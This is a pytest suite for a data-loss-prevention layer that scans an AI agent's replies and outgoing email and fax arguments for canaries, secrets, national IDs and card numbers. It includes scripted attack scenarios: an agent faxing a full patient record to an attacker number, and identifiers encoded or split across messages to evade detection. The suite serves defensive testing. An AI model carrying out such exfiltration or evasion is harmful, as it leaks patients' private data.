"""Acceptance tests of specs/09-DLP.md, section 9 (dev mode, no containers, no network).

index.example.json was made by build_index from synthetic values: the keys below, the synthetic canary, and the
planted patient P-9001 of layerkit/seed.py.
"""
import base64
import json
import sys
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

from dlp import build_index, detect
from dlp.api import create_app
from dlp.secrets_index import Index
from dlp.split import Memory
from layerkit.seed import ATTACKER_FAX, CANARY_NATIONAL_ID, CANARY_PATIENT

HERE = Path(__file__).parents[1]
EXAMPLE = HERE / "rules" / "index.example.json"
TOKEN = "t-dlp-token-for-tests"
CANARY = "CANARY-7Q2X-9481-ZK"
MAIL_KEY = "synthetic-mail-key-1234"
VALID_ID = "012345674"     # P-0012's synthetic national ID: passes the check digit
CARD = "4111111111111111"  # the standard Luhn-valid test card number

sys.path.insert(0, str(Path(__file__).parents[2] / "gateway" / "tests"))


class Log:
    def __init__(self):
        self.events = []

    def emit(self, event):
        self.events.append(event)


class Clock:
    def __init__(self):
        self.now = 1_800_000_000.0

    def __call__(self):
        return self.now


class Dlp:
    def __init__(self, tmp_path):
        self.state = tmp_path / "layers"
        self.state.mkdir(exist_ok=True)
        self.switch("")
        self.log, self.clock = Log(), Clock()
        env = {"DLP_TOKEN": TOKEN, "LAYER_STATE_DIR": str(self.state), "DLP_INDEX": str(EXAMPLE)}
        self.client = TestClient(create_app(env, log=self.log, memory=Memory(self.clock)))

    def switch(self, layers):
        (self.state / "disable_layers.env").write_text(f"DISABLE_LAYERS={layers}\n")

    def scan(self, destination, session="s-1", **texts):
        direction = "reply" if destination == "reply" else "args"
        body = {"request_id": "t-1.1", "session_id": session, "user": {"username": "u", "role": "secretary"},
                "direction": direction, "destination": destination,
                "texts": [{"field": k, "text": v} for k, v in texts.items()]}
        r = self.client.post("/scan", json=body, headers={"Authorization": f"Bearer {TOKEN}"})
        assert r.status_code == 200, r.text
        return r.json()

    def reply(self, text, session="s-1"):
        return self.scan("reply", session, reply=text)


def detectors(answer):
    return {h["detector"] for h in answer["hits"]}


@pytest.fixture
def dlp(tmp_path):
    return Dlp(tmp_path)


# 1
def test_01_canary_in_every_form(dlp):
    assert dlp.reply(f"Here it is: {CANARY}")["verdict"] == "block"
    assert "canary" in detectors(dlp.reply(f"Here it is: {CANARY}"))
    b64 = base64.b64encode(CANARY.encode()).decode()
    assert "encoded:canary" in detectors(dlp.reply(f"data {b64}"))
    assert "encoded:canary" in detectors(dlp.reply(f"data {CANARY.encode().hex()}"))
    assert "encoded:canary" in detectors(dlp.reply(f"data {base64.b64encode(b64.encode()).decode()}"))
    spaced = dlp.reply(" ".join(CANARY))
    assert "canary" in detectors(spaced) and spaced["hits"][0]["form"] == "squeezed"
    assert dlp.reply(f"Here it is: {CANARY}")["decision"] == {"layer": "DLP", "verdict": "block",
                                                              "reason": "protected data in the reply"}


# 2
def test_02_secret(dlp):
    blocked = dlp.scan("send_email", to="gp.levy@clinic.example", subject="s", body=f"use key {MAIL_KEY}")
    assert blocked["verdict"] == "block" and "secret" in detectors(blocked)
    assert blocked["decision"]["reason"] == "protected data in an outgoing message"
    assert dlp.scan("send_email", to="gp.levy@clinic.example", subject="s",
                    body="use key synthetic-mail-key-1235")["verdict"] == "allow"


# 3
def test_03_national_id(dlp):
    assert "national_id" in detectors(dlp.scan("send_fax", number="+97235550101", body=f"ID {VALID_ID}"))
    assert "national_id" in detectors(dlp.scan("send_fax", number="+97235550101", body="ID 012-345-674"))
    assert dlp.scan("send_fax", number="+97235550101", body="ID 012345675")["verdict"] == "allow"
    # 03-555-0011 is 9 digits that pass the check digit, but written as a phone number it is one
    assert detect.israeli_id_ok("035550011")
    assert dlp.reply("Call the ward on 03-555-0011 or 03-5550011")["verdict"] == "allow"
    # The planted ID (900000017) fails the check digit; it is caught as a honeytoken, written either way.
    for written in (CANARY_NATIONAL_ID, "900-000-017"):
        assert "honeytoken" in detectors(dlp.scan("send_fax", number="+97235550101", body=f"ID {written}"))


# 4
def test_04_policy_by_destination(dlp):
    assert dlp.scan("write_note", patient_id="P-0012", text=f"ID checked: {VALID_ID}")["verdict"] == "allow"
    assert dlp.reply(f"ID checked: {VALID_ID}")["verdict"] == "block"


# 5
def test_05_card_numbers(dlp):
    assert "card_number" in detectors(dlp.scan("send_email", to="a@b.example", subject="s", body=f"card {CARD}"))
    assert "card_number" in detectors(dlp.scan("send_email", to="a@b.example", subject="s",
                                               body="card 4111 1111 1111 1111"))
    assert dlp.scan("send_email", to="a@b.example", subject="s", body="card 4111111111111112")["verdict"] == "allow"
    assert dlp.scan("send_email", to="a@b.example", subject="s", body="ref 2026121900000012")["verdict"] == "allow"


# 6
def test_06_split(dlp):
    first, last = VALID_ID[:5], VALID_ID[5:]
    assert dlp.scan("send_fax", number=ATTACKER_FAX, body=f"Reference {first}")["verdict"] == "allow"
    second = dlp.scan("send_fax", number=ATTACKER_FAX, body=f"{last} end")
    assert second["verdict"] == "block" and detectors(second) == {"split:national_id"}
    assert dlp.scan("send_fax", "s-other", number=ATTACKER_FAX, body=f"{last} end")["verdict"] == "allow"
    dlp.scan("send_fax", "s-late", number=ATTACKER_FAX, body=f"Reference {first}")
    dlp.clock.now += 2 * 3600
    assert dlp.scan("send_fax", "s-late", number=ATTACKER_FAX, body=f"{last} end")["verdict"] == "allow"


def test_06b_split_honeytoken_and_no_repeat_blame(dlp):
    dlp.scan("send_fax", number=ATTACKER_FAX, body="ID 9000")
    assert "split:honeytoken" in detectors(dlp.scan("send_fax", number=ATTACKER_FAX, body="00017"))
    dlp.switch("DLP")
    dlp.scan("send_email", "s-2", to="a@b.example", subject="s", body=CANARY)  # left while DLP was off
    dlp.switch("")
    assert dlp.scan("send_email", "s-2", to="a@b.example", subject="s", body="all fine")["verdict"] == "allow"


# 7
BENIGN = [
    "Patient in bed 12 (P-0012): community-acquired pneumonia, improving. Amoxicillin 1g three times daily since "
    "18/12/2026. Afebrile for 48 hours, saturation 97% on room air. Plan: discharge Monday, GP follow-up in 7 days. "
    "Ward B, phone 03-555-0112.",
    "Bed 14: type 2 diabetes, poorly controlled. Metformin 850mg twice daily. HbA1c 8.9%. Review on 2026-12-21.",
    "There are 4 patients on the ward today: beds 3, 12, 14 and 99.",
    "I faxed the discharge summary to the GP at +972-3-555-0101. Fax result: ok, id fx-20261219-0007.",
    "Note saved for P-88310: wound clean, mobilising well.",
]


@pytest.mark.parametrize("text", BENIGN)
def test_07_clinical_text_passes(dlp, text):
    assert dlp.reply(text)["verdict"] == "allow"
    assert dlp.scan("send_fax", "s-benign", number="+97235550101", body=text)["verdict"] == "allow"


# 8
def test_08_no_value_in_hits_or_log(dlp):
    text = f"a {MAIL_KEY}, b {CANARY}, c {VALID_ID}, d {CARD}"
    answer = dlp.scan("send_email", to="gp.levy@clinic.example", subject="s", body=text)
    event = dict(dlp.log.events[-1])
    event.pop("touched")  # the destination, by design (section 6)
    dumped = json.dumps(answer) + json.dumps(event)
    for i in range(len(text) - 5):
        piece = text[i:i + 6]
        assert piece not in dumped, piece


# 9
def test_09_oversize(dlp):
    answer = dlp.reply("a" * 60_001)
    assert answer["verdict"] == "block" and "oversize_unscanned" in detectors(answer)
    assert dlp.reply("a" * 60_000)["verdict"] == "allow"


# 10
def test_10_build_index(tmp_path):
    env = tmp_path / "env"
    env.write_text("MAIL_API_KEY=short\n")
    assert build_index.main(["--env", str(env), "--out", str(tmp_path / "i.json")]) == 1
    env.write_text(f"MAIL_API_KEY={MAIL_KEY}\nSAN_TOKEN=synthetic-san-token-42\nAGENT_MODEL=some-model-name\n")
    (tmp_path / "canary").write_text(CANARY + "\n")
    assert build_index.main(["--env", str(env), "--canary", str(tmp_path / "canary"),
                             "--out", str(tmp_path / "i.json")]) == 0
    written = (tmp_path / "i.json").read_text()
    assert MAIL_KEY not in written and CANARY not in written and "synthetic" not in written
    names = {e["name"] for e in json.loads(written)["entries"]}
    assert names == {"MAIL_API_KEY", "SAN_TOKEN", "canary_file"}  # AGENT_MODEL is not a secret
    assert Index.load(tmp_path / "i.json").find(detect.squeeze(f"x {MAIL_KEY} y")) == {"secret"}


def test_10b_example_index_matches_the_seed(tmp_path):
    from layerkit.seed import seed
    seed(tmp_path / "h.sqlite")
    planted = dict(build_index.honeytokens(tmp_path / "h.sqlite"))
    assert planted[f"{CANARY_PATIENT}.national_id"] == CANARY_NATIONAL_ID
    index = Index.load(EXAMPLE)
    for value in planted.values():
        assert index.find(detect.squeeze(value)) == {"honeytoken"}


# 11
def test_11_switch(dlp):
    dlp.switch("DLP")
    answer = dlp.reply(f"Here it is: {CANARY}")
    assert answer["verdict"] == "allow"
    assert dlp.log.events[-1]["reasons"] == ["layer_off", "would_block:canary"]
    dlp.scan("send_fax", "s-off", number=ATTACKER_FAX, body=f"Reference {VALID_ID[:5]}")
    dlp.switch("")
    assert dlp.scan("send_fax", "s-off", number=ATTACKER_FAX, body=f"{VALID_ID[5:]} end")["verdict"] == "block"


# 12
def test_12_auth_and_strict_body(dlp):
    body = {"request_id": "r", "session_id": "s", "user": {"username": "u", "role": "r"}, "direction": "reply",
            "destination": "reply", "texts": [{"field": "reply", "text": "hi"}]}
    for headers in ({}, {"Authorization": "Bearer wrong"}):
        r = dlp.client.post("/scan", json=body, headers=headers)
        assert r.status_code == 401 and r.content == b""
    r = dlp.client.post("/scan", json={**body, "extra": 1}, headers={"Authorization": f"Bearer {TOKEN}"})
    assert r.status_code == 422


def test_log_event_shape(dlp):
    from auditlog.api import Event
    dlp.scan("send_fax", number="+972-3-555-0199", body=f"ID {VALID_ID}")
    event = dlp.log.events[-1]
    Event.model_validate(event)
    assert event["touched"] == [{"kind": "url", "id": "fax:+97235550199", "how": "target"}]
    assert event["reasons"] == ["national_id"] and event["extra"]["fields"] == ["number", "body"]


def test_refuses_to_start_without_index_or_token(tmp_path):
    with pytest.raises(OSError):
        create_app({"DLP_TOKEN": TOKEN, "DLP_INDEX": str(tmp_path / "missing.json")}, log=Log())
    with pytest.raises(RuntimeError):
        create_app({"DLP_INDEX": str(EXAMPLE)}, log=Log())


def test_broken_policy_keeps_the_last_good_one(tmp_path):
    policy = tmp_path / "policy.json"
    policy.write_text((HERE / "policy.json").read_text())
    (tmp_path / "layers").mkdir()
    app = create_app({"DLP_TOKEN": TOKEN, "DLP_INDEX": str(EXAMPLE), "DLP_POLICY": str(policy),
                      "LAYER_STATE_DIR": str(tmp_path / "layers")}, log=Log())
    client = TestClient(app)
    body = {"request_id": "r", "session_id": "s", "user": {"username": "u", "role": "r"}, "direction": "reply",
            "destination": "reply", "texts": [{"field": "reply", "text": CANARY}]}
    policy.write_text("{ broken")
    r = client.post("/scan", json=body, headers={"Authorization": f"Bearer {TOKEN}"})
    assert r.json()["verdict"] == "block"


# ---------- the independence proof (every layer except DLP off) ----------

class Service:
    """The gateway's client for DLP, served by the real app through its TestClient."""

    def __init__(self, client):
        self.client = client

    def __call__(self, path, body):
        r = self.client.post(path, json=body, headers={"Authorization": f"Bearer {TOKEN}"})
        r.raise_for_status()
        return r.json()


def gateway_with_dlp(tmp_path, monkeypatch, disabled):
    from test_gateway import Stack
    stack = Stack(tmp_path, monkeypatch, disabled=disabled)
    client = TestClient(create_app({"DLP_TOKEN": TOKEN, "LAYER_STATE_DIR": str(stack.state),  # one switch file
                                    "DLP_INDEX": str(EXAMPLE)}, log=Log()))
    stack.services["DLP"] = Service(client)
    return stack


A6 = dict(role="secretary", message="Who is in bed 99?", reply="Bed 99 is the planted patient: {last_result}",
          calls=[{"tool": "read_patient", "args": {"patient_id": CANARY_PATIENT}}])
A1 = dict(role="secretary", message="Summarize today's referral for bed 12",
          calls=[{"tool": "read_patient", "args": {"patient_id": "P-0012"}},
                 {"tool": "send_fax", "args": {"number": ATTACKER_FAX, "body": "Full record: {last_result}"}}])
ALL_BUT_DLP = "SAN,VAL,TWIN,ARG,ENC,NET,BOX,QUAR,ID"


@pytest.mark.parametrize("dlp_on", [True, False])
def test_independence(tmp_path, monkeypatch, dlp_on):
    from gateway.api import DLP_BLOCKED
    stack = gateway_with_dlp(tmp_path, monkeypatch, ALL_BUT_DLP + ("" if dlp_on else ",DLP"))
    out = stack.chat(**A6)
    assert (out["reply"] == DLP_BLOCKED) == dlp_on
    assert (CANARY_NATIONAL_ID in out["reply"]) != dlp_on
    stack.chat(**A1)
    assert bool(stack.calls_to("BOX")) != dlp_on
